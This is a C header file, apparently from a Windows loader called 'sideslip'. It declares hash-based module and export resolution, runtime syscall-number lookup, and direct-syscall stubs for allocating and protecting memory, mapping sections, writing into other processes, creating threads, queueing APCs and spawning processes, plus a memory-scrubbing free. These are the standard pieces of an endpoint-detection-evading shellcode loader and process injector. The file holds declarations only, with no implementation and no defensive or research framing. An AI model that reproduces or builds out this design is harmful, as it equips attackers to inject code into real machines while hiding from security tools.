#ifndef SIDESLIP_SYSCALLS_H
#define SIDESLIP_SYSCALLS_H

#include <windows.h>

typedef LONG (NTAPI* ntclose_t)(HANDLE);
typedef LONG (NTAPI* ntdelayexecution_t)(BOOLEAN, LARGE_INTEGER*);
typedef LONG (NTAPI* ldrgetprocedureaddress_t)(PVOID, PVOID, ULONG, PVOID*);
typedef PVOID (WINAPI* virtualalloc_t)(PVOID, SIZE_T, DWORD, DWORD);
typedef BOOL (WINAPI* virtualprotect_t)(PVOID, SIZE_T, DWORD, PDWORD);
typedef HMODULE (WINAPI* loadlibrarya_t)(LPCSTR);
typedef FARPROC (WINAPI* getprocaddress_t)(HMODULE, LPCSTR);
typedef HMODULE (WINAPI* getmodulehandlea_t)(LPCSTR);
typedef BOOL (WINAPI* freelibrary_t)(HMODULE);
typedef DWORD (WINAPI* getmodulefilenamea_t)(HMODULE, LPSTR, DWORD);
typedef HANDLE (WINAPI* createfilea_t)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI* readfile_t)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef DWORD (WINAPI* setfilepointer_t)(HANDLE, LONG, PLONG, DWORD);

typedef struct ctx_s {
    PVOID ntdll;
    PVOID kernel32;
    PVOID kernelbase;
    ntclose_t NtClose;
    ntdelayexecution_t NtDelayExecution;
    ldrgetprocedureaddress_t LdrGetProcedureAddress;
    virtualalloc_t VirtualAlloc;
    virtualprotect_t VirtualProtect;
    loadlibrarya_t LoadLibraryA;
    getprocaddress_t GetProcAddress;
    getmodulehandlea_t GetModuleHandleA;
    freelibrary_t FreeLibrary;
    getmodulefilenamea_t GetModuleFileNameA;
    createfilea_t CreateFileA;
    readfile_t ReadFile;
    setfilepointer_t SetFilePointer;
    PVOID self;
} ctx_t;

PVOID ss_find_module(ctx_t* ctx, unsigned int namehash);
PVOID ss_export_by_hash(ctx_t* ctx, PVOID base, unsigned int fhash);

int ss_system32(ctx_t* ctx, WCHAR* out, int outchars);

void ss_dbg(const char* msg);

void ss_scrub_free(ctx_t* ctx, void* base, size_t size);

unsigned int ss_syscall_number(ctx_t* ctx, unsigned int namehash);
void ss_resolve_ssns(ctx_t* ctx);

long sl_NtAllocateVirtualMemory(void*, void**, unsigned long long, unsigned long long*, unsigned long, unsigned long);
long sl_NtProtectVirtualMemory(void*, void**, unsigned long long*, unsigned long, unsigned long*);

long sl_NtCreateThreadEx(void**, unsigned long, void*, void*, void*, void*, unsigned long, unsigned long long, unsigned long long, unsigned long long, void*);
long sl_NtFreeVirtualMemory(void*, void**, unsigned long long*, unsigned long);
long sl_NtCreateFile(void**, unsigned long, void*, void*, unsigned long long*, unsigned long, unsigned long, unsigned long, unsigned long, void*, unsigned long);
long sl_NtReadFile(void*, void*, void*, void*, void*, void*, unsigned long, void*, void*, long);
long sl_NtCreateSection(void**, unsigned long, void*, unsigned long long*, unsigned long, unsigned long, void*);
long sl_NtMapViewOfSection(void*, void*, void**, unsigned long long, unsigned long long, unsigned long long*, unsigned long long*, unsigned long*, unsigned long, unsigned long);
long sl_NtUnmapViewOfSection(void*, void*);

long sl_NtQueueApcThread(void*, void*, void*, void*, void*);
long sl_NtResumeThread(void*, unsigned long*);
long sl_NtTestAlert(void);

long sl_NtQuerySystemInformation(unsigned long, void*, unsigned long, unsigned long*);
long sl_NtOpenProcess(void**, unsigned long, void*, void*);
long sl_NtWriteVirtualMemory(void*, void*, void*, unsigned long long, unsigned long long*);
long sl_NtCreateUserProcess(void**, void**, unsigned long, unsigned long, void*, void*,
                            unsigned long, unsigned long, void*, void*, void*);

extern volatile unsigned int ssn_NtAllocateVirtualMemory;
extern volatile unsigned int ssn_NtProtectVirtualMemory;
extern volatile unsigned int ssn_NtCreateThreadEx;
extern volatile unsigned int ssn_NtFreeVirtualMemory;
extern volatile unsigned int ssn_NtCreateFile;
extern volatile unsigned int ssn_NtReadFile;
extern volatile unsigned int ssn_NtCreateSection;
extern volatile unsigned int ssn_NtMapViewOfSection;
extern volatile unsigned int ssn_NtUnmapViewOfSection;
extern volatile unsigned int ssn_NtQueueApcThread;
extern volatile unsigned int ssn_NtResumeThread;
extern volatile unsigned int ssn_NtTestAlert;
extern volatile unsigned int ssn_NtQuerySystemInformation;
extern volatile unsigned int ssn_NtOpenProcess;
extern volatile unsigned int ssn_NtWriteVirtualMemory;
extern volatile unsigned int ssn_NtCreateUserProcess;

#endif
